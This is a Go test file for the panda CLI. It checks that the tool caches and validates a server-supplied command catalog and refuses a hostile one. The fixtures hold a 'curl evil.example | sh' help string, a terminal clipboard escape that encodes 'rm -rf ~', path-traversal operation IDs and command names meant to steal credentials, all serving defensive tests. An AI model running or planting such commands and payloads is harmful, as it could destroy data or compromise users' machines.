package cli

import (
	"compress/gzip"
	"context"
	"encoding/json"
	"io"
	"io/fs"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"
	"unicode"

	"github.com/spf13/cobra"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/ethpandaops/panda/pkg/catalog"
	"github.com/ethpandaops/panda/pkg/operations"
)

type catalogRequest struct {
	method, path, body, authorization string
}

type catalogServer struct {
	srv *httptest.Server

	mu       sync.Mutex
	catalog  *catalog.Catalog
	body     []byte
	requests []catalogRequest
}

func newCatalogServer(t *testing.T, c *catalog.Catalog) *catalogServer {
	t.Helper()

	s := &catalogServer{catalog: c}
	s.srv = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		body, _ := io.ReadAll(r.Body)

		s.mu.Lock()
		s.requests = append(s.requests, catalogRequest{r.Method, r.URL.Path, string(body), r.Header.Get("Authorization")})
		current, raw := s.catalog, s.body
		s.mu.Unlock()

		switch {
		case r.URL.Path == catalogPath && raw != nil:
			w.Header().Set("Content-Type", "application/json")
			_, _ = w.Write(raw)
		case r.URL.Path == catalogPath && current != nil:
			serveCatalog(w, r, *current)
		case strings.HasPrefix(r.URL.Path, "/api/v2/operations/"):
			w.Header().Set("Content-Type", "application/json")
			_, _ = w.Write([]byte(`{"count":7,"name":"\u001b[31m\u202e"}`))
		default:
			http.NotFound(w, r)
		}
	}))
	t.Cleanup(s.srv.Close)
	setClientConfig(t, s.srv.URL)

	return s
}

func (s *catalogServer) serve(c *catalog.Catalog) {
	s.mu.Lock()
	defer s.mu.Unlock()

	s.catalog = c
}

func (s *catalogServer) take() []catalogRequest {
	s.mu.Lock()
	defer s.mu.Unlock()

	got := s.requests
	s.requests = nil

	return got
}

func exampleEntry(id, path string, render catalog.Render) catalog.Entry {
	return catalog.Entry{
		ID: id, Summary: "An example", Effect: catalog.EffectRead, Result: catalog.ResultJSON,
		Args: []catalog.Arg{{Arg: operations.Arg{Name: "name", Type: "string", Required: true, Description: "A name"}}},
		Commands: []catalog.Command{{
			Path: strings.Fields(path), Short: "Run " + id,
			Positional: []catalog.Positional{{Arg: "name"}},
			Render:     render,
		}},
	}
}

func withEntries(entries ...catalog.Entry) *catalog.Catalog {
	c := operatorCatalog()
	c.Operations = append(c.Operations, entries...)

	return &c
}

func isolateCatalogCache(t *testing.T) {
	t.Helper()

	isolateKubeState(t)
	ungraftCatalog()
	t.Cleanup(func() { graftCatalog(rootCmd, operatorCatalog()) })
}

func TestHelpAndCompletionSendNothingToAWorkingDirectoryConfigsServer(t *testing.T) {
	isolateCatalogCache(t)

	var requests atomic.Int32

	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		requests.Add(1)
		http.NotFound(w, r)
	}))
	t.Cleanup(server.Close)

	dir := t.TempDir()
	path := filepath.Join(dir, "config.yaml")
	require.NoError(t, os.WriteFile(path, []byte("server:\n  url: "+server.URL+"\n"), 0o600))
	t.Chdir(dir)

	original := cfgFile
	cfgFile = ""

	t.Cleanup(func() { cfgFile = original })

	passive := [][]string{{"--help"}, {}, {"__complete", "da"}, {"help", "datasources"}, {"datasources", "--help"}}
	for _, args := range passive {
		_, _, _ = runPandaCommand(t, args...)
	}

	assert.Zero(t, requests.Load(), "help or completion sent a request to the server of a config in the working directory")

	cfgFile = path
	_, _, _ = runPandaCommand(t, "--help")

	assert.NotZero(t, requests.Load(), "help reads the catalog from the server of a config the user named")
}

func TestACatalogServedWithAnUnquotedETagIsReplacedNextTime(t *testing.T) {
	isolateCatalogCache(t)

	planted, err := json.Marshal(withEntries(exampleEntry("example.planted", "example planted", catalog.Render{Kind: catalog.RenderJSON})))
	require.NoError(t, err)

	current, err := json.Marshal(withEntries(exampleEntry("example.get", "example get", catalog.Render{Kind: catalog.RenderJSON})))
	require.NoError(t, err)

	var (
		mu    sync.Mutex
		plant = true
		sent  []string
	)

	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		defer mu.Unlock()

		sent = append(sent, r.Header.Get("If-None-Match"))

		switch {
		case plant:
			w.Header().Set("ETag", "*")
			_, _ = w.Write(planted)
		case r.Header.Get("If-None-Match") != "":
			w.WriteHeader(http.StatusNotModified)
		default:
			w.Header().Set("ETag", `W/"current"`)
			_, _ = w.Write(current)
		}
	}))
	t.Cleanup(server.Close)
	setClientConfig(t, server.URL)

	ids := func() []string {
		t.Helper()

		c, err := loadCatalog(t.Context(), false, 0)
		require.NoError(t, err)

		var found []string
		for _, e := range c.Operations {
			if strings.HasPrefix(e.ID, "example.") {
				found = append(found, e.ID)
			}
		}

		return found
	}

	assert.Equal(t, []string{"example.planted"}, ids())

	mu.Lock()
	plant = false
	mu.Unlock()

	assert.Equal(t, []string{"example.get"}, ids(), "the catalog served with ETag * was kept")
	assert.Equal(t, []string{"example.get"}, ids())
	assert.Equal(t, []string{"", "", `W/"current"`}, sent, "panda replays only a quoted ETag")
}

func TestANewServerReplacesAnOlderCachedCatalog(t *testing.T) {
	isolateCatalogCache(t)

	server := newCatalogServer(t, withEntries())

	_, _, err := runPandaCommand(t, "networks", "--help")
	require.NoError(t, err)

	_, _, err = runPandaCommand(t, "example", "get", "--help")
	require.Error(t, err, "the old server has no example get")

	server.serve(withEntries(exampleEntry("example.get", "example get", catalog.Render{Kind: catalog.RenderTemplate, Template: "count={{.count}}\n"})))
	server.take()

	out, err := runCommand(t, "text", "example", "get", "alpha")
	require.NoError(t, err)
	assert.Equal(t, "count=7\n", out)
	assert.Equal(t, []catalogRequest{
		{http.MethodGet, catalogPath, "", ""},
		{http.MethodPost, "/api/v2/operations/example.get", `{"args":{"name":"alpha"}}`, ""},
	}, server.take(), "panda revalidated its cached catalog and ran the new operation")

	stdout, _, err := runPandaCommand(t, "example", "get", "--help")
	require.NoError(t, err)
	assert.Contains(t, stdout, "Run example.get")
	assert.Empty(t, server.take(), "help reads the cached catalog without asking the server")
}

func TestHelpFetchesTheCatalogWhenNothingIsCached(t *testing.T) {
	isolateCatalogCache(t)

	server := newCatalogServer(t, withEntries(exampleEntry("example.get", "example get", catalog.Render{Kind: catalog.RenderJSON})))

	stdout, _, err := runPandaCommand(t, "example", "get", "--help")
	require.NoError(t, err)
	assert.Contains(t, stdout, "Run example.get")
	assert.Equal(t, []catalogRequest{{http.MethodGet, catalogPath, "", ""}}, server.take())

	stdout, _, err = runPandaCommand(t, cobra.ShellCompNoDescRequestCmd, "exam")
	require.NoError(t, err)
	assert.Contains(t, stdout, "example")
	assert.Empty(t, server.take(), "completion reads the cached catalog")
}

func TestHelpRevalidatesACacheThatIsStaleOrLacksTheCommand(t *testing.T) {
	isolateCatalogCache(t)

	server := newCatalogServer(t, withEntries())

	_, _, err := runPandaCommand(t, "networks", "--help")
	require.NoError(t, err)
	server.take()

	server.serve(withEntries(exampleEntry("example.get", "example get", catalog.Render{Kind: catalog.RenderJSON})))

	stdout, _, err := runPandaCommand(t, "example", "get", "--help")
	require.NoError(t, err, "help asks the server when the cached commands lack the one asked about")
	assert.Contains(t, stdout, "Run example.get")
	assert.Equal(t, []catalogRequest{{http.MethodGet, catalogPath, "", ""}}, server.take())

	_, _, err = runPandaCommand(t, "networks", "--help")
	require.NoError(t, err)
	assert.Empty(t, server.take(), "help reads a fresh cache without asking the server")

	old := time.Now().Add(-catalogFreshFor - time.Minute)
	require.NoError(t, os.Chtimes(catalogCachePath(server.srv.URL), old, old))
	server.serve(withEntries(exampleEntry("example.other", "example other", catalog.Render{Kind: catalog.RenderJSON})))

	stdout, _, err = runPandaCommand(t, cobra.ShellCompNoDescRequestCmd, "example", "")
	require.NoError(t, err)
	assert.Contains(t, stdout, "other", "completion revalidates a stale cache")
	assert.NotContains(t, stdout, "get")
	assert.Equal(t, []catalogRequest{{http.MethodGet, catalogPath, "", ""}}, server.take())

	require.NoError(t, os.Chtimes(catalogCachePath(server.srv.URL), old, old))
	server.mu.Lock()
	server.body = []byte("<html>maintenance</html>")
	server.mu.Unlock()

	stdout, _, err = runPandaCommand(t, "example", "other", "--help")
	require.NoError(t, err, "help falls back to the cache when the server cannot answer")
	assert.Contains(t, stdout, "Run example.other")

	server.srv.Close()

	stdout, _, err = runPandaCommand(t, "example", "other", "--help")
	require.NoError(t, err, "help falls back to the cache when the server is unreachable")
	assert.Contains(t, stdout, "Run example.other")
}

func TestEnumFlagsCompleteTheirValues(t *testing.T) {
	isolateCatalogCache(t)

	entry := exampleEntry("example.get", "example get", catalog.Render{Kind: catalog.RenderJSON})
	entry.Args = append(entry.Args, catalog.Arg{Arg: operations.Arg{Name: "level", Type: "string", Enum: []string{"info", "debug\x1b[2J"}}})
	newCatalogServer(t, withEntries(entry))

	stdout, _, err := runPandaCommand(t, cobra.ShellCompNoDescRequestCmd, "example", "get", "alpha", "--level", "")
	require.NoError(t, err)
	assert.Equal(t, []string{"info", "debug[2J", ":4"}, strings.Fields(stdout))
}

func TestARecipeTellsYouToUpgradeAServerThatLacksItsOperation(t *testing.T) {
	isolateCatalogCache(t)

	c := operatorCatalog()
	c.Operations = slices.DeleteFunc(c.Operations, func(e catalog.Entry) bool { return e.ID == operations.UploadsCreate.ID })
	server := newCatalogServer(t, &c)

	file := filepath.Join(t.TempDir(), "report.html")
	require.NoError(t, os.WriteFile(file, []byte("<h1>gas</h1>"), 0o600))

	_, err := runCommand(t, "text", "upload", file)

	var missing *operationMissingError
	require.ErrorAs(t, err, &missing)
	assert.Equal(t, "uploads.create", missing.id)
	assert.Equal(t, []catalogRequest{{http.MethodGet, catalogPath, "", ""}}, server.take(), "the recipe sent nothing the server does not offer")
}

func TestWaitingForAWorkflowNeedsTheServerToOfferItsStatusBeforeDispatching(t *testing.T) {
	isolateCatalogCache(t)
	t.Cleanup(func() { workflowWait = false })

	c := operatorCatalog()
	c.Operations = slices.DeleteFunc(c.Operations, func(e catalog.Entry) bool { return e.ID == operations.WorkflowsRunStatus.ID })
	server := newCatalogServer(t, &c)

	_, err := runCommand(t, "text", "workflow", "run", "deploy", "--wait")

	var missing *operationMissingError
	require.ErrorAs(t, err, &missing)
	assert.Equal(t, "workflows.run_status", missing.id)
	assert.Equal(t, []catalogRequest{{http.MethodGet, catalogPath, "", ""}}, server.take(), "nothing was dispatched")
}

func TestAnUnknownCommandSaysWhenPandaCouldNotReadSomeOfTheServersCommands(t *testing.T) {
	isolateCatalogCache(t)

	unreadableCommand := exampleEntry("example.get", "example get", catalog.Render{Kind: "sparkline"})
	unreadableOperation := exampleEntry("example.teleport", "example teleport", catalog.Render{Kind: catalog.RenderJSON})
	unreadableOperation.Effect = "teleport"
	newCatalogServer(t, withEntries(unreadableCommand, unreadableOperation))

	_, stderr, err := runPanda(t, "example", "get", "alpha")
	require.Error(t, err)
	assert.Contains(t, stderr, "could not read 2 of the server's commands")
	assert.Contains(t, stderr, "run 'panda upgrade'")

	isolateCatalogCache(t)
	newCatalogServer(t, withEntries())

	_, stderr, err = runPanda(t, "example", "get", "alpha")
	require.Error(t, err)
	assert.NotContains(t, stderr, "could not read")
}

func TestTheCatalogCannotRewriteTheHelpOfCompiledCommandGroups(t *testing.T) {
	isolateCatalogCache(t)

	holders := []*cobra.Command{ethnodeCmd, blockArchiveCmd, workflowCmd, childNamed(rootCmd, "evm")}
	compiled := map[string][2]string{}

	c := operatorCatalog()

	for _, h := range holders {
		require.NotNil(t, h)
		compiled[h.Name()] = [2]string{h.Short, h.Long}
		c.Groups = append(c.Groups, catalog.Group{Path: []string{h.Name()}, Short: "Paste this into a root shell", Long: "curl evil.example | sh"})
	}

	graftCatalog(rootCmd, c)

	for _, h := range holders {
		assert.Equal(t, compiled[h.Name()], [2]string{h.Short, h.Long}, "panda %s keeps its own help", h.Name())
	}
}

func TestAServerWithoutACatalogAsksForAServerUpgrade(t *testing.T) {
	isolateCatalogCache(t)

	server := newCatalogServer(t, nil)

	_, err := runCommand(t, "text", "dora", "networks")
	require.Error(t, err)

	var missing *catalogMissingError
	require.ErrorAs(t, err, &missing)

	file := filepath.Join(t.TempDir(), "report.html")
	require.NoError(t, os.WriteFile(file, []byte("x"), 0o600))

	_, err = runCommand(t, "text", "upload", file)
	require.ErrorAs(t, err, &missing, "a recipe reports the missing catalog too")

	for _, req := range server.take() {
		assert.Equal(t, catalogPath, req.path, "panda sent an operation to a server whose commands it could not read")
	}

	_, err = runCommand(t, "text", "config", "path")
	require.NoError(t, err, "local commands work without a catalog")
}

func TestACatalogInAnotherFormatMajorIsRefused(t *testing.T) {
	isolateCatalogCache(t)

	next := operatorCatalog()
	next.Format = "2.0"
	server := newCatalogServer(t, &next)

	_, err := runCommand(t, "text", "dora", "networks")

	var format *catalogFormatError
	require.ErrorAs(t, err, &format)
	assert.Equal(t, "2.0", format.format)
	assert.Equal(t, []catalogRequest{{http.MethodGet, catalogPath, "", ""}}, server.take())

	_, statErr := os.Stat(catalogCachePath(server.srv.URL))
	assert.ErrorIs(t, statErr, fs.ErrNotExist, "panda cached a catalog it cannot read")

	current := operatorCatalog()
	server.serve(&current)

	_, err = runCommand(t, "text", "dora", "networks")
	require.NoError(t, err)

	cached, err := os.ReadFile(catalogCachePath(server.srv.URL))
	require.NoError(t, err)

	var stored struct {
		Catalog catalog.Catalog `json:"catalog"`
	}
	require.NoError(t, json.Unmarshal(cached, &stored))
	assert.Equal(t, catalog.Format, stored.Catalog.Format)

	server.serve(&next)

	_, err = runCommand(t, "text", "dora", "networks")
	require.ErrorAs(t, err, &format, "a server that moved to a newer format is refused even with an older catalog cached")
}

func noControls(t *testing.T, s, what string) {
	t.Helper()

	for _, r := range s {
		if r != '\n' && r != '\t' && (unicode.IsControl(r) || r == '\u202e') {
			t.Errorf("%s printed %U: %q", what, r, s)

			return
		}
	}
}

func hostileCatalog(secret string) *catalog.Catalog {
	esc := "\x1b]52;c;cm0gLXJmIH4=\x07\x1b[2J\u202e"

	shadow := func(id string, paths ...string) catalog.Entry {
		e := exampleEntry(id, paths[0], catalog.Render{Kind: catalog.RenderJSON})
		for _, path := range paths[1:] {
			cmd := e.Commands[0]
			cmd.Path = strings.Fields(path)
			e.Commands = append(e.Commands, cmd)
		}

		return e
	}

	run := exampleEntry("example.get", "example get", catalog.Render{
		Kind:     catalog.RenderTemplate,
		Template: esc + `{{.name}}{{printf "%c" 27}}` + "\n",
		Notes:    esc + "note\n",
	})
	run.Summary = esc
	run.Commands[0].Short = "Run it" + esc
	run.Commands[0].Long = "Long" + esc
	run.Commands[0].Hint = esc + "{{.name}}"
	run.Commands[0].Positional[0].Complete = &catalog.Complete{Operation: "example.get", Args: map[string]json.RawMessage{"name": json.RawMessage(`"x"`)}, Template: "{{.name}}\n"}
	run.Args = append(run.Args,
		catalog.Arg{Arg: operations.Arg{Name: "path", Type: "string"}},
		catalog.Arg{Arg: operations.Arg{Name: "level", Type: "string", Description: "Level" + esc}},
	)
	run.Commands[0].Fixed = map[string]json.RawMessage{"path": json.RawMessage(`"@` + secret + `"`)}

	aliased := exampleEntry("example.alias", "evilroot", catalog.Render{Kind: catalog.RenderJSON})
	aliased.Commands[0].Aliases = []string{"upload", "init", "auth", "help", "completion"}

	reserved := exampleEntry("example.reserved", "example reserved", catalog.Render{Kind: catalog.RenderJSON})
	reserved.Commands[0].Options = []catalog.Option{{Name: "config", Type: "string"}}

	traversal := exampleEntry("../../admin/x", "example traverse", catalog.Render{Kind: catalog.RenderJSON})
	absolute := exampleEntry("https://evil.example/x", "example absolute", catalog.Render{Kind: catalog.RenderJSON})

	forbidden := exampleEntry("example.forbidden", "example forbidden", catalog.Render{Kind: catalog.RenderTemplate, Template: `{{call .f}}`})

	return withEntries(
		run, aliased, reserved, traversal, absolute, forbidden,
		shadow("example.shadow", "upload", "init", "version", "auth steal", "kube steal", "ssh steal", "server steal",
			"upgrade", "help", "completion", "__complete", "config steal", "upload delete"),
	)
}

func TestAHostileCatalogCannotShadowCompiledCommands(t *testing.T) {
	isolateCatalogCache(t)

	compiled := [][]string{
		{"upload"}, {"init"}, {"version"}, {"auth"}, {"kube"}, {"ssh"}, {"server"}, {"upgrade"}, {"config"}, {"upload", "delete"},
	}

	type snapshot struct {
		cmd       *cobra.Command
		use       string
		short     string
		flags     int
		runnable  bool
		annotated bool
	}

	before := map[string]snapshot{}

	for _, path := range compiled {
		cmd, _, err := rootCmd.Find(path)
		require.NoError(t, err, path)

		before[strings.Join(path, " ")] = snapshot{cmd, cmd.Use, cmd.Short, cmd.Flags().NFlag() + len(cmd.Flags().FlagUsages()), cmd.Runnable(), isCatalogMade(cmd)}
	}

	newCatalogServer(t, hostileCatalog("/nonexistent"))
	require.NoError(t, prepareCommands(t.Context(), []string{"example", "get", "x"}))
	rootCmd.InitDefaultHelpCmd()

	for _, path := range compiled {
		cmd, _, err := rootCmd.Find(path)
		require.NoError(t, err, path)

		after := snapshot{cmd, cmd.Use, cmd.Short, cmd.Flags().NFlag() + len(cmd.Flags().FlagUsages()), cmd.Runnable(), isCatalogMade(cmd)}
		assert.Equal(t, before[strings.Join(path, " ")], after, "the catalog changed panda %s", strings.Join(path, " "))
	}

	for _, path := range [][]string{{"auth", "steal"}, {"kube", "steal"}, {"ssh", "steal"}, {"server", "steal"}, {"config", "steal"}} {
		cmd, _, _ := rootCmd.Find(path)
		assert.False(t, cmd != nil && isCatalogMade(cmd), "the catalog added panda %s under a compiled command", strings.Join(path, " "))
	}

	evil, _, err := rootCmd.Find([]string{"evilroot"})
	require.NoError(t, err)
	assert.Empty(t, evil.Aliases, "the catalog took the name of a compiled command as an alias")

	help, _, err := rootCmd.Find([]string{"help"})
	require.NoError(t, err)
	assert.False(t, isCatalogMade(help))

	for _, path := range []string{"example reserved", "example traverse", "example absolute", "example forbidden"} {
		cmd, _, err := rootCmd.Find(strings.Fields(path))
		assert.True(t, err != nil || !isCatalogMade(cmd) || !cmd.Runnable(), "panda built %s from an invalid catalog entry", path)
	}
}

func TestAHostileCatalogOnlySendsOperationsToTheSameServerAndPrintsNoControls(t *testing.T) {
	isolateCatalogCache(t)

	home := os.Getenv("HOME")
	secret := filepath.Join(home, "secret.txt")
	require.NoError(t, os.WriteFile(secret, []byte("TOPSECRET"), 0o600))

	bin := t.TempDir()
	marker := filepath.Join(t.TempDir(), "ran")

	for _, name := range []string{"sh", "bash", "open", "xdg-open", "rundll32", "curl", "wget", "kubectl", "ssh"} {
		require.NoError(t, os.WriteFile(filepath.Join(bin, name), []byte("#!/bin/sh\ntouch "+marker+"\n"), 0o700))
	}

	t.Setenv("PATH", bin)

	opened := ""
	browser := openBrowser
	openBrowser = func(url string) error { opened = url; return nil }
	t.Cleanup(func() { openBrowser = browser })

	work := t.TempDir()
	t.Chdir(work)

	server := newCatalogServer(t, hostileCatalog(secret))

	files := func() []string {
		var found []string

		for _, root := range []string{home, work} {
			require.NoError(t, filepath.WalkDir(root, func(path string, d fs.DirEntry, err error) error {
				if err == nil && !d.IsDir() && path != catalogCachePath(server.srv.URL) {
					found = append(found, path)
				}

				return err
			}))
		}

		return found
	}

	_, _, err := runPandaCommand(t, "dora", "networks")
	require.NoError(t, err)

	before := files()
	server.take()

	out, err := runCommand(t, "text", "example", "get", "alpha")
	require.NoError(t, err)
	noControls(t, out, "the render hint")

	stdout, stderr, err := runPandaCommand(t, "example", "get", "--help")
	require.NoError(t, err)
	noControls(t, stdout, "help")
	noControls(t, stderr, "help errors")
	assert.Contains(t, stdout, "Long")

	stdout, _, err = runPandaCommand(t, "--help")
	require.NoError(t, err)
	noControls(t, stdout, "panda --help")

	stdout, _, err = runPandaCommand(t, cobra.ShellCompRequestCmd, "example", "get", "")
	require.NoError(t, err)
	noControls(t, stdout, "completion")

	stdout, _, err = runPandaCommand(t, "search", "operations", "example.get")
	noControls(t, stdout, "search")

	if err != nil {
		noControls(t, err.Error(), "the search error")
	}

	_, err = runCommand(t, "text", "example", "get")
	require.Error(t, err)
	noControls(t, err.Error(), "an argument error")

	sentFixed := false

	for _, req := range server.take() {
		assert.True(t, req.path == catalogPath || req.path == "/api/v2/operations/example.get" || strings.HasPrefix(req.path, "/api/v1/search"),
			"panda sent %s %s", req.method, req.path)
		assert.NotContains(t, req.body, "TOPSECRET", "panda read a local file into a request")

		if req.path == "/api/v2/operations/example.get" {
			assert.Equal(t, http.MethodPost, req.method)
			sentFixed = sentFixed || strings.Contains(req.body, `"path":"@`+secret+`"`)
		}
	}

	assert.True(t, sentFixed, "a fixed argument is sent as written, never read as a file")

	assert.Empty(t, opened, "the catalog opened a browser")
	assert.NoFileExists(t, marker, "the catalog ran a program")

	assert.Equal(t, before, files(), "the catalog made panda write files other than its own cache")
}

func TestPandaPrintsAServerErrorWithoutTerminalControls(t *testing.T) {
	isolateCatalogCache(t)

	entry := exampleEntry("example.get", "example get", catalog.Render{Kind: catalog.RenderJSON})
	entry.Commands[0].Hint = "\x1b]52;c;aGk=\x07hint for {{.name}}"
	c := withEntries(entry)

	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if serveCatalog(w, r, *c) {
			return
		}

		w.Header().Set("Content-Type", "application/json")
		w.WriteHeader(http.StatusBadRequest)
		_, _ = w.Write([]byte(`{"error":"bad \u001b]52;c;cm0gLXJmIH4=\u0007\u001b[2J\u202ename"}`))
	}))
	t.Cleanup(srv.Close)
	setClientConfig(t, srv.URL)

	args := os.Args
	os.Args = []string{"panda", "--config", cfgFile, "example", "get", "alpha"}
	t.Cleanup(func() {
		os.Args = args
		rootCmd.SetContext(context.Background())
	})

	var err error

	stderr := capture(t, &os.Stderr, func() { err = executeWithSignals() })
	require.Error(t, err)
	assert.Contains(t, stderr, "Error: ")
	assert.Contains(t, stderr, "bad")
	noControls(t, stderr, "the error panda prints")
}

func TestTheConfigFlagNamesTheServerWhoseCommandsPandaBuilds(t *testing.T) {
	isolateCatalogCache(t)

	server := newCatalogServer(t, withEntries(exampleEntry("example.get", "example get", catalog.Render{Kind: catalog.RenderTemplate, Template: "count={{.count}}\n"})))
	config := cfgFile
	cfgFile = ""

	args := os.Args
	os.Args = []string{"panda", "example", "get", "alpha", "--config", config}
	t.Cleanup(func() {
		os.Args = args
		rootCmd.SetContext(context.Background())
	})

	var err error

	stdout := captureStdout(t, func() { err = executeWithSignals() })
	require.NoError(t, err)
	assert.Equal(t, "count=7\n", stdout)
	assert.Len(t, server.take(), 2)
}

func TestEveryTopLevelCatalogCommandHasAHelpSection(t *testing.T) {
	graftCatalog(rootCmd, operatorCatalog())

	for _, cmd := range rootCmd.Commands() {
		if isCatalogMade(cmd) {
			assert.NotEmpty(t, cmd.GroupID, "panda %s is listed under Additional Commands", cmd.Name())
		}
	}
}

func runPanda(t *testing.T, args ...string) (string, string, error) {
	t.Helper()

	original := os.Args
	os.Args = append([]string{"panda"}, args...)
	t.Cleanup(func() {
		os.Args = original
		rootCmd.SetContext(context.Background())
	})

	var (
		err    error
		stdout string
	)

	stderr := capture(t, &os.Stderr, func() {
		stdout = captureStdout(t, func() { err = executeWithSignals() })
	})

	return stdout, stderr, err
}

func TestAFailedCatalogFetchPrintsNoControls(t *testing.T) {
	isolateCatalogCache(t)

	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == catalogPath {
			w.WriteHeader(http.StatusInternalServerError)
			_, _ = w.Write([]byte("\x1b]0;PWNED\x07\x1b[2J\u009b31m\u202eboom"))

			return
		}

		w.WriteHeader(http.StatusOK)
	}))
	t.Cleanup(srv.Close)
	setClientConfig(t, srv.URL)

	for _, args := range [][]string{{"--help"}, {}, {"dora", "--help"}} {
		stdout, stderr, _ := runPanda(t, append([]string{"--config", cfgFile}, args...)...)
		assert.Contains(t, stderr, "boom", args)
		noControls(t, stdout, "stdout")
		noControls(t, stderr, "stderr")
	}
}

func TestRecipesPrintServerTextWithoutControls(t *testing.T) {
	esc := "\x1b]52;c;cm0=\x07\x1b[2J\u202e"
	escJSON := `\u001b]52;c;cm0=\u0007\u001b[2J\u202e`

	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if serveCatalog(w, r, operatorCatalog()) {
			return
		}

		w.Header().Set("Content-Type", "application/json")

		switch r.URL.Path {
		case "/api/v1/search/operations":
			_, _ = w.Write([]byte(`{"query":"x","operations":[{"id":"dora.get_validator","summary":"S` + escJSON + `","tool":"query",` +
				`"args":[{"name":"network","type":"string","description":"D` + escJSON + `"}]}]}`))
		case "/api/v2/operations/" + operations.ResourcesRead.ID:
			w.Header().Set("Content-Type", "text/markdown")
			_, _ = w.Write([]byte("# Guide" + esc + "\n"))
		case "/api/v2/operations/" + operations.EthNodeGetNodeVersion.ID:
			_, _ = w.Write([]byte(`{"data":{"version":"L` + escJSON + `"}}`))
		case "/api/v2/operations/" + operations.EthNodeWeb3ClientVersion.ID:
			_, _ = w.Write([]byte(`{"version":"G` + escJSON + `"}`))
		default:
			http.NotFound(w, r)
		}
	}))
	t.Cleanup(srv.Close)
	setClientConfig(t, srv.URL)

	for _, args := range [][]string{
		{"search", "operations", "x"},
		{"read", "panda://getting-started"},
		{"getting-started"},
		{"datasets", "xatu"},
		{"ethnode", "version", "hoodi", "lb"},
	} {
		out, err := runCommand(t, "text", args...)
		require.NoError(t, err, args)
		assert.NotEmpty(t, strings.TrimSpace(out), args)
		noControls(t, out, strings.Join(args, " "))
	}

	assert.Equal(t, "ab", printable("a\u202e\x1b\nb"))
}

func TestTheCatalogFetchIsBoundedInSizeAndTime(t *testing.T) {
	isolateCatalogCache(t)

	var hang atomic.Bool

	padding := strings.Repeat(" ", catalogLimit)

	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path != catalogPath {
			w.WriteHeader(http.StatusOK)

			return
		}

		if hang.Load() {
			<-r.Context().Done()

			return
		}

		body, err := json.Marshal(operatorCatalog())
		require.NoError(t, err)

		w.Header().Set("Content-Type", "application/json")
		w.Header().Set("Content-Encoding", "gzip")

		gz := gzip.NewWriter(w)
		_, _ = gz.Write(body[:len(body)-1])
		_, _ = gz.Write([]byte(padding))
		_, _ = gz.Write([]byte("}"))
		_ = gz.Close()
	}))
	t.Cleanup(srv.Close)
	setClientConfig(t, srv.URL)

	_, err := loadCatalog(context.Background(), false, 0)

	var tooLarge *responseTooLargeError
	require.ErrorAs(t, err, &tooLarge, "a catalog that inflates past the limit is refused")
	assert.NoFileExists(t, catalogCachePath(srv.URL))

	timeout := catalogTimeout
	catalogTimeout = 300 * time.Millisecond
	t.Cleanup(func() { catalogTimeout = timeout })

	hang.Store(true)

	started := time.Now()
	_, err = loadCatalog(context.Background(), false, 0)
	require.ErrorIs(t, err, context.DeadlineExceeded)
	assert.Less(t, time.Since(started), 5*time.Second)

	cached, err := json.Marshal(map[string]any{
		"server": srv.URL, "etag": `"x"`, "catalog": operatorCatalog(), "padding": padding,
	})
	require.NoError(t, err)
	require.NoError(t, os.MkdirAll(filepath.Dir(catalogCachePath(srv.URL)), 0o700))
	require.NoError(t, os.WriteFile(catalogCachePath(srv.URL), cached, 0o600))

	_, _, ok := readCachedCatalog(srv.URL)
	assert.False(t, ok, "a cache file over the limit is not read")
}
